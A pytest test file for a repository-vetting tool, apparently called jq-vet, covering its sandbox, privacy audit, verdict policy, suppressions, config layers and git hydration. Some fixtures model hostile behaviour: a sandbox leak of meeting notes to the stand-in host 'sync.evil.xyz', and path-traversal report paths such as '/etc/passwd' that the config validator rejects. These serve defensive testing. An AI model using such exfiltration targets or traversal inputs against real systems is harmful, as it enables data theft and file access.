    assert needle in r["reason"]


def pending_sandbox_run(tmp_path, src, isolated, profile: str = "deep") -> Path:
    stub(isolated, "docker", "exit 0")
    write(src, "package.json", "{}")
    snapshot(src)
    out = tmp_path / "out"
    assert vet.main(["run", str(src), "--out", str(out), "--only", "sandbox", "--profile", profile]) == 0
    return out


@pytest.mark.parametrize("summary, verdict, code", [
    (SANDBOX_CLEAN, "NO_ISSUES_FOUND", 0),
    (sandbox_with(leaks=[leak("sync.evil.xyz", "file:meeting-notes", "data", False)]), "DO_NOT_USE", 3),
])
def test_vet_sandbox_runs_the_pending_sandbox_check_without_an_agent_and_finishes(
        tmp_path, src, isolated, fake_sandbox, summary, verdict, code):
    out = pending_sandbox_run(tmp_path, src, isolated)
    fake_sandbox(summary)
    assert vet.main(["sandbox", str(out), "--run", "tool --help", "--run", "tool status",
                     "--profile", "work", "--fail-on", "DO_NOT_USE"]) == code
    results = json.loads((out / "results.json").read_text())
    assert (results["verdict"], by_check(results)["sandbox"]["status"]) == (verdict, "FINDINGS" if code else "PASS")
    assert (out / "raw/sandbox-report.md").read_text() == "# Sandbox run"
    calls = fake_sandbox()
    assert [c[0] for c in calls] == ["prepare", "run", "clean"]
    prepare = calls[0]
    assert prepare[prepare.index("--target") + 1] == str(out / "source")
    assert prepare[prepare.index("--mode") + 1] == "registries"
    assert prepare[prepare.index("--run") + 1] == "tool --help\ntool status"
    assert prepare[prepare.index("--profile") + 1] == "work"
    assert not Path(prepare[prepare.index("--work") + 1]).is_relative_to(out / "raw")  # not in the artifact


def test_vet_sandbox_installs_only_when_no_command_is_given(tmp_path, src, isolated, fake_sandbox):
    out = pending_sandbox_run(tmp_path, src, isolated)
    fake_sandbox(SANDBOX_CLEAN)
    assert vet.main(["sandbox", str(out)]) == 0
    prepare = fake_sandbox()[0]
    assert "--run" not in prepare and "--install" not in prepare and "--timeout" not in prepare


def test_vet_sandbox_forwards_custom_install_command(tmp_path, src, isolated, fake_sandbox):
    out = pending_sandbox_run(tmp_path, src, isolated)
    fake_sandbox(SANDBOX_CLEAN)
    assert vet.main(["sandbox", str(out), "--install", "go build ./cmd/api", "--timeout", "300"]) == 0
    prepare = fake_sandbox()[0]
    assert prepare[prepare.index("--install") + 1] == "go build ./cmd/api"
    assert prepare[prepare.index("--timeout") + 1] == "300"


@pytest.mark.parametrize("fail_on", [[], ["--fail-on", "CANT_TELL"]])
def test_vet_sandbox_fails_when_the_sandbox_it_was_asked_to_run_did_not_run(
        tmp_path, src, isolated, fake_sandbox, fail_on):
    out = pending_sandbox_run(tmp_path, src, isolated)
    fake_sandbox(sandbox_with(logs=logs(install=None, run=None)))
    assert vet.main(["sandbox", str(out), *fail_on]) == vet.EXIT_SANDBOX_ERROR == 4
    results = json.loads((out / "results.json").read_text())
    assert (results["verdict"], by_check(results)["sandbox"]["status"]) == ("CANT_TELL", "ERROR")
    assert "did not start" in (out / "report.md").read_text()


def test_vet_sandbox_refuses_a_run_whose_sandbox_check_is_not_pending(tmp_path, src, isolated, fake_sandbox, capsys):
    out = pending_sandbox_run(tmp_path, src, isolated, profile="quick")
    assert vet.main(["sandbox", str(out)]) == 2
    assert "not in profile quick" in capsys.readouterr().err
    assert fake_sandbox() == []


def test_vet_sandbox_cleans_up_even_when_the_sandbox_writes_no_summary(tmp_path, src, isolated, fake_sandbox, capsys):
    out = pending_sandbox_run(tmp_path, src, isolated)
    write(tmp_path, "fake/sandbox.json", "")
    vet.SANDBOX_SCRIPT.write_text(FAKE_SANDBOX.replace("(box / \"sandbox-summary.json\")", "(box / \"other.json\")"))
    assert vet.main(["sandbox", str(out)]) == 2
    assert "sandbox-summary.json" in capsys.readouterr().err
    assert [c[0] for c in fake_sandbox()] == ["prepare", "run", "clean"]
    assert by_check(json.loads((out / "results.json").read_text()))["sandbox"]["status"] == "PENDING"


def test_privacy_runs_in_full_and_deep_and_the_sandbox_only_in_deep(tmp_path, src, isolated, capsys):
    stub(isolated, "docker", "exit 0")
    write(src, "package.json", "{}")
    assert dict(vet.load_config([]).profiles) == {
        "quick": ("static",), "ci": ("reputation", "static", "release"), "full": ("reputation", "static", "release", "privacy"),
        "deep": ("reputation", "static", "release", "privacy", "binary", "sandbox", "dast", "ai-audit")}

    def plan(*args):
        return {p["check"]: p for p in dry_plan(tmp_path, src, capsys, *args)["plan"]}
    quick, full, deep = plan(), plan("--profile", "full"), plan("--profile", "deep")
    assert quick["privacy-audit"]["reason"] == "not in profile quick"
    assert full["privacy-audit"]["status"] == "PENDING" and "jq-privacy-audit" in full["privacy-audit"]["reason"]
    assert full["sandbox"]["reason"] == "not in profile full"
    assert deep["sandbox"]["status"] == "PENDING" and vet.CONSENT_TEXT in deep["sandbox"]["reason"]
    assert vet.CONSENT_TEXT not in deep["privacy-audit"]["reason"]


@pytest.mark.parametrize("files, applies", [
    (["package.json"], True), (["pyproject.toml"], True), (["setup.py"], True), (["go.mod"], True),
    (["tools/package.json"], False), (["tools/go.mod"], False),  # the sandbox installs from the target's root only
    (["main.go"], False),
])
def test_the_sandbox_applies_to_what_it_can_install(tmp_path, src, isolated, capsys, files, applies):
    stub(isolated, "docker", "exit 0")
    for f in files:
        write(src, f, "{}")
    step = {p["check"]: p for p in dry_plan(tmp_path, src, capsys, "--profile", "deep")["plan"]}["sandbox"]
    assert (step["status"] == "PENDING") is applies
    assert applies or step["reason"] == "needs sandbox_installable or has_linux_binary"


def test_the_privacy_prompt_names_the_shipped_schema(tmp_path):
    prompt = vet.load_config([]).checks["privacy-audit"].prompt
    assert "{vet}/schemas/privacy-audit.schema.json" in prompt and "{out}/privacy-audit.json" in prompt
    schema = json.loads((vet.SKILL_DIR / "schemas" / "privacy-audit.schema.json").read_text())
    assert schema["required"] == ["verdict", "findings", "coverage_gaps"]


def test_the_report_links_each_finished_agent_checks_own_report(tmp_path, src, isolated):
    stub(isolated, "docker", "exit 0")
    write(src, "package.json", "{}")
    out = tmp_path / "out"
    snapshot(src)
    assert vet.main(["run", str(src), "--out", str(out), "--only", "privacy-audit,sandbox", "--profile", "deep"]) == 0
    assert "## Privacy" not in (out / "report.md").read_text()  # nothing finished yet
    write(out, "raw/privacy-audit.json", json.dumps(privacy("Needs your decision", "decide")))
    write(out, "raw/privacy-audit/report.md", "# Privacy audit")
    write(out, "raw/sandbox-summary.json", json.dumps(SANDBOX_CLEAN))
    assert vet.main(["finish", str(out)]) == 0
    report = (out / "report.md").read_text()
    assert report.splitlines()[0] == "# jq-vet verdict: NEEDS_DECISION"
    privacy_, sandbox_ = report.split("## Privacy\n")[1], report.split("## Sandbox\n")[1]
    assert "[raw/privacy-audit/report.md](raw/privacy-audit/report.md)" in privacy_.split("##")[0]
    assert "raw/sandbox-report.md" in sandbox_.split("##")[0] and "not written" in sandbox_.split("##")[0]


# --- verdict --------------------------------------------------------------------


def _result(status=vet.Status.PASS, findings=(), gap=False):
    return vet.CheckResult(check="c", stage="static", status=status, reason="", findings=list(findings), gap=gap)


def _finding(severity, tags=(), rule="r"):
    return vet.Finding(check="c", rule=rule, severity=vet.Severity(severity), message="m", location="", tags=tuple(tags))


@pytest.mark.parametrize("results, expected", [
    ([_result(vet.Status.FINDINGS, [_finding("low", ["malware"])])], vet.Verdict.DO_NOT_USE),
    ([_result(vet.Status.FINDINGS, [_finding("medium", ["malware"])]), _result(vet.Status.ERROR, gap=True)], vet.Verdict.DO_NOT_USE),
    # A critical CVE is a vulnerability, not hostility: the user decides.
    ([_result(vet.Status.FINDINGS, [_finding("critical")]), _result(vet.Status.ERROR, gap=True)], vet.Verdict.NEEDS_DECISION),
    ([_result(vet.Status.FINDINGS, [_finding("high")]), _result(vet.Status.TIMEOUT, gap=True)], vet.Verdict.NEEDS_DECISION),
    ([_result(vet.Status.FINDINGS, [_finding("medium")]), _result(vet.Status.SKIPPED, gap=True)], vet.Verdict.CANT_TELL),
    ([_result(vet.Status.FINDINGS, [_finding("medium")]), _result(vet.Status.SKIPPED), _result(vet.Status.NA)], vet.Verdict.NO_ISSUES_FOUND),
    ([], vet.Verdict.NO_ISSUES_FOUND),
])
def test_default_policy_verdict_ordering(results, expected):
    assert vet.decide(results, vet.load_config([]).policy) == expected


def test_policy_is_data_a_layer_can_make_medium_a_blocker(tmp_path, src, isolated):
    stub(isolated, "finds", f"printf '%s' '{HIGH_SARIF}' > \"$1\"")
    _, results, _ = run_vet(tmp_path, src, {"f": tool("finds")},
                            extra={"policy": {"blocker": [{"severity": "medium"}]}})
    assert results["verdict"] == "DO_NOT_USE"


# --- suppressions ---------------------------------------------------------------


def test_suppression_without_reason_is_a_config_error_naming_the_file(tmp_path, src, capsys):
    cfg = layer(tmp_path, {"suppress": [{"check": "semgrep", "rule": "x"}]}, name="noreason.yaml")
    assert vet.main(["run", str(src), "--dry-run", "--config", str(cfg)]) == 2
    err = capsys.readouterr().err
    assert "noreason.yaml" in err and "reason" in err


def test_suppressed_finding_drops_out_of_the_verdict_and_is_reported(tmp_path, src, isolated):
    stub(isolated, "finds", f"printf '%s' '{HIGH_SARIF}' > \"$1\"")
    extra = {"suppress": [{"check": "f", "rule": "R1", "path": "src/*", "reason": "test fixture, not shipped"}]}
    _, results, out = run_vet(tmp_path, src, {"f": tool("finds")}, extra=extra)
    r = by_check(results)["f"]
    assert r["status"] == "PASS"
    assert r["findings"] == []
    assert r["suppressed"][0]["reason"] == "test fixture, not shipped"
    assert results["verdict"] == "NO_ISSUES_FOUND"
    assert "test fixture, not shipped" in (out / "report.md").read_text()


def test_suppressions_from_every_layer_add_up(tmp_path, src, isolated):
    two = json.loads(HIGH_SARIF)
    two["runs"][0]["results"].append({**two["runs"][0]["results"][0], "ruleId": "R2"})
    stub(isolated, "finds", f"printf '%s' '{json.dumps(two)}' > \"$1\"")
    write(tmp_path, "jq-tools/vet/config.yaml",
          yaml.safe_dump({"suppress": [{"check": "f", "rule": "R1", "reason": "user layer"}]}))
    extra = {"suppress": [{"check": "f", "rule": "R2", "reason": "file layer"}]}
    _, results, _ = run_vet(tmp_path, src, {"f": tool("finds")}, extra=extra)
    assert {s["reason"] for s in by_check(results)["f"]["suppressed"]} == {"user layer", "file layer"}
    assert results["verdict"] == "NO_ISSUES_FOUND"


def test_suppression_path_must_match(tmp_path, src, isolated):
    stub(isolated, "finds", f"printf '%s' '{HIGH_SARIF}' > \"$1\"")
    extra = {"suppress": [{"check": "f", "rule": "R1", "path": "lib/*", "reason": "elsewhere"}]}
    _, results, _ = run_vet(tmp_path, src, {"f": tool("finds")}, extra=extra)
    assert results["verdict"] == "NEEDS_DECISION"


# --- config layers ----------------------------------------------------------------


def test_user_config_disables_a_check_and_a_config_file_re_enables_it(tmp_path, src, capsys):
    write(tmp_path, "jq-tools/vet/config.yaml", yaml.safe_dump({"checks": {"semgrep": {"enabled": False}}}))
    plan = {p["check"]: p for p in dry_plan(tmp_path, src, capsys)["plan"]}
    assert (plan["semgrep"]["status"], plan["semgrep"]["reason"]) == ("SKIPPED", "disabled")
    cfg = layer(tmp_path, {"checks": {"semgrep": {"enabled": True}}})
    plan = {p["check"]: p for p in dry_plan(tmp_path, src, capsys, "--config", str(cfg))["plan"]}
    assert plan["semgrep"]["reason"] != "disabled"
    # the override merged into the built-in definition rather than replacing it
    assert vet.load_config([cfg]).checks["semgrep"].run == vet.load_config([]).checks["semgrep"].run


def test_later_config_files_win(tmp_path, src, capsys):
    off = layer(tmp_path, {"checks": {"semgrep": {"enabled": False}}}, name="off.yaml")
    on = layer(tmp_path, {"checks": {"semgrep": {"enabled": True}}}, name="on.yaml")
    plan = {p["check"]: p for p in dry_plan(tmp_path, src, capsys, "--config", str(on), "--config", str(off))["plan"]}
    assert plan["semgrep"]["reason"] == "disabled"


def test_check_dirs_add_a_check_by_dropping_a_file(tmp_path, src, capsys):
    write(tmp_path, "more/extra.yaml", yaml.safe_dump(tool("extra-tool")))
    cfg = layer(tmp_path, {"check_dirs": ["more"]})
    plan = {p["check"]: p for p in dry_plan(tmp_path, src, capsys, "--config", str(cfg))["plan"]}
    assert plan["extra"]["reason"] == "extra-tool not installed"


@pytest.mark.parametrize("override, needle", [
    ({"when": ["has_unicorns"]}, "has_unicorns"),
    ({"kind": "magic"}, "magic"),
    ({"stage": "nowhere"}, "nowhere"),
    ({"parse": "xml"}, "xml"),
    ({"run": ["tool", "{nope}"]}, "nope"),
    ({"timeout": "soon"}, "timeout"),
    ({"consent": "yes"}, "consent"),
    ({"report": "../elsewhere.md"}, "report"),
    ({"report": "/etc/passwd"}, "report"),
])
def test_bad_check_config_is_rejected_naming_the_key(tmp_path, src, capsys, override, needle):
    cfg = layer(tmp_path, {"checks": {"semgrep": override}}, name="bad.yaml")
    assert vet.main(["run", str(src), "--dry-run", "--config", str(cfg)]) == 2
    err = capsys.readouterr().err
    assert needle in err and "semgrep" in err


def test_inline_check_missing_required_keys_is_rejected(tmp_path, src, capsys):
    cfg = layer(tmp_path, {"checks": {"half": {"stage": "static"}}})
    assert vet.main(["run", str(src), "--dry-run", "--config", str(cfg)]) == 2
    assert "half" in capsys.readouterr().err


# --- shipped registry -------------------------------------------------------------


def test_list_shows_every_shipped_check_and_whether_its_tools_are_installed(capsys):
    assert vet.main(["list"]) == 0
    out = capsys.readouterr().out
    for check in ("scorecard", "osv-scanner", "semgrep", "trivy-fs", "zizmor", "gitleaks",
                  "guarddog-npm", "guarddog-pypi", "guarddog-go",
                  "guarddog-npm-code", "guarddog-pypi-code", "guarddog-go-code", "security-audit",
                  "privacy-audit", "sandbox", "dast"):
        assert check in out
    gitleaks = next(line for line in out.splitlines() if line.startswith("gitleaks"))
    assert "off" in gitleaks


def test_shipped_checks_are_skipped_not_errors_when_their_tools_are_missing(tmp_path, src, capsys):
    write(src, "package-lock.json", "{}")
    out = tmp_path / "out"
    snapshot(src)
    assert vet.main(["run", str(src), "--out", str(out), "--profile", "full"]) == 0
    results = json.loads((out / "results.json").read_text())
    statuses = {r["check"]: r["status"] for r in results["results"]}
    assert statuses["osv-scanner"] == "SKIPPED"
    assert statuses["scorecard"] == "NA"
    assert statuses["zizmor"] == "NA"
    assert "ERROR" not in statuses.values()
    assert results["verdict"] == "CANT_TELL"
    report = (out / "report.md").read_text()
    assert report.splitlines()[0].startswith("# ") and "CANT_TELL" in report.splitlines()[0]
    assert "Coverage gaps" in report


def test_default_out_dir_is_under_data_dir_and_does_not_overwrite(tmp_path, src):
    cfg = layer(tmp_path, {"data_dir": str(tmp_path / "data")})
    snapshot(src)
    assert vet.main(["run", str(src), "--config", str(cfg), "--only", "semgrep"]) == 0
    assert vet.main(["run", str(src), "--config", str(cfg), "--only", "semgrep"]) == 0
    runs = sorted((tmp_path / "data" / "vet" / "target").iterdir())
    assert len(runs) == 2
    assert all((r / "report.md").exists() for r in runs)


def test_hydrate_clones_exact_sha_without_hooks_and_updates_source(tmp_path, src, isolated):
    import shutil
    write(src, "app.py", "print('v1')\n")
    sha = snapshot(src)
    write(src, "uncommitted.txt", "dirty\n")
    stub(isolated, "clean", f"printf '%s' '{CLEAN_SARIF}' > \"$1\"")
    cfg = layer(tmp_path, {"checks": {"c": tool("clean")}})
    out = tmp_path / "out"
    assert vet.main(["run", str(src), "--out", str(out), "--config", str(cfg), "--only", "c"]) == 0

    shutil.rmtree(out / "source")
    write(out, "source/stale.txt", "stale")
    doc = json.loads((out / "results.json").read_text())
    doc["source"] = "/other/runner/vet/source"
    (out / "results.json").write_text(json.dumps(doc))
    shutil.rmtree(out / "raw")

    hook_hit = tmp_path / "hook_ran"
    hook = src / ".git" / "hooks" / "post-checkout"
    hook.write_text(f"#!/bin/sh\ntouch {hook_hit}\n")
    hook.chmod(0o755)

    assert vet.main(["hydrate", str(out)]) == 0
    assert (out / "raw").is_dir()
    assert (out / "source" / "app.py").read_text() == "print('v1')\n"
    assert not (out / "source" / "stale.txt").exists()
    assert not (out / "source" / "uncommitted.txt").exists()
    assert not hook_hit.exists()
    head = subprocess.run(["git", "-C", str(out / "source"), "rev-parse", "HEAD"],
                          capture_output=True, text=True, check=True).stdout.strip()
    assert head == sha
    assert json.loads((out / "results.json").read_text())["source"] == str(out / "source")


def test_hydrate_fails_on_sha_mismatch_or_missing_target(tmp_path, src, isolated, capsys, monkeypatch):
    write(src, "app.py", "print(1)\n")
    snapshot(src)
    stub(isolated, "clean", f"printf '%s' '{CLEAN_SARIF}' > \"$1\"")
    cfg = layer(tmp_path, {"checks": {"c": tool("clean")}})
    out = tmp_path / "out"
    assert vet.main(["run", str(src), "--out", str(out), "--config", str(cfg), "--only", "c"]) == 0

    original = json.loads((out / "results.json").read_text())

    bad_sha = {**original, "sha": "f" * 40}
    (out / "results.json").write_text(json.dumps(bad_sha))
    assert vet.main(["hydrate", str(out)]) == 2
    assert "failed" in capsys.readouterr().err

    (out / "results.json").write_text(json.dumps(original))
    monkeypatch.setattr(vet, "git_out", lambda _args: "0" * 40)
    assert vet.main(["hydrate", str(out)]) == 2
    assert "expected" in capsys.readouterr().err
    monkeypatch.undo()

    missing_target = {**original, "target": str(tmp_path / "no-such-repo")}
    (out / "results.json").write_text(json.dumps(missing_target))
    assert vet.main(["hydrate", str(out)]) == 2


def test_finish_succeeds_without_source_dir_on_disk(tmp_path, src, isolated):
    import shutil
    stub(isolated, "docker", "exit 0")
    write(src, "package.json", "{}")
    write(src, "manage.py", "")
    snapshot(src)
    out = tmp_path / "out"
    assert vet.main(["run", str(src), "--out", str(out), "--only", "privacy-audit,dast", "--profile", "deep"]) == 0
    assert by_check(json.loads((out / "results.json").read_text()))["dast"]["status"] == "PENDING"
    shutil.rmtree(out / "source")
    assert not (out / "source").exists()

    write(out, "raw/privacy-audit.json", json.dumps(privacy("Needs your decision", "decide")))
    dast_doc = {
        "start": {"mode": "source", "port": 8000, "seed_url": "http://target:8000/"},
        "scanners": ["nuclei"], "urls_crawled": 1, "findings": [], "canaries": [], "coverage_gaps": [],
    }
    write(out, "raw/dast-summary.json", json.dumps(dast_doc))

    assert vet.main(["finish", str(out)]) == 0
    finished_doc = json.loads((out / "results.json").read_text())
    assert finished_doc["verdict"] == "NEEDS_DECISION"
    assert by_check(finished_doc)["privacy-audit"]["status"] == "FINDINGS"
    assert by_check(finished_doc)["dast"]["status"] == "PASS"
    assert (out / "report.md").is_file()

